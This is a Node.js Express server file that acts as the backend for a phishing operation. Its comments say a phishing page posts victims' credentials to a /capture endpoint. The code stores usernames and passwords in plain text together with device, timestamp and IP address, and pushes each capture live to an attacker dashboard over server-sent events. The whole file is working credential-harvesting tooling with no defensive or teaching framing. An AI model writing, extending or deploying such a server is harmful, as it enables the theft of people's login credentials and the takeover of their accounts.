const express = require('express');
const cors = require('cors');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// In-memory store — resets on server restart (no database needed)
let captures = [];
let clients = []; // SSE clients (dashboard connections)

// ── SSE: Dashboard connects here and listens for live events ──────────
app.get('/events', (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.flushHeaders();

  // Send all existing captures on connect so dashboard catches up
  res.write(`data: ${JSON.stringify({ type: 'history', captures })}\n\n`);

  clients.push(res);

  req.on('close', () => {
    clients = clients.filter(c => c !== res);
  });
});

// ── POST: Phishing page submits credentials here ──────────────────────
app.post('/capture', (req, res) => {
  const { username, password, device, elapsed } = req.body;

  if (!username || !password) {
    return res.status(400).json({ error: 'Missing fields' });
  }

  const capture = {
    id: captures.length + 1,
    username: username.trim(),
    password: password.trim(),
    device: device || 'Unknown device',
    elapsed: elapsed || '—',
    timestamp: new Date().toLocaleTimeString('en-US', {
      hour: '2-digit', minute: '2-digit', second: '2-digit'
    }),
    ip: req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'Hidden'
  };

  captures.push(capture);

  // Push to all connected dashboard clients instantly
  const payload = `data: ${JSON.stringify({ type: 'capture', capture })}\n\n`;
  clients.forEach(client => client.write(payload));

  res.json({ ok: true });
});

// ── DELETE: Clear all captures (dashboard "CLEAR" button) ─────────────
app.delete('/captures', (req, res) => {
  captures = [];
  const payload = `data: ${JSON.stringify({ type: 'clear' })}\n\n`;
  clients.forEach(client => client.write(payload));
  res.json({ ok: true });
});

// ── Health check ──────────────────────────────────────────────────────
app.get('/', (req, res) => {
  res.json({
    status: 'SBC Capture Server running',
    captures: captures.length,
    clients: clients.length
  });
});

app.listen(PORT, () => {
  console.log(`SBC capture server running on port ${PORT}`);
});
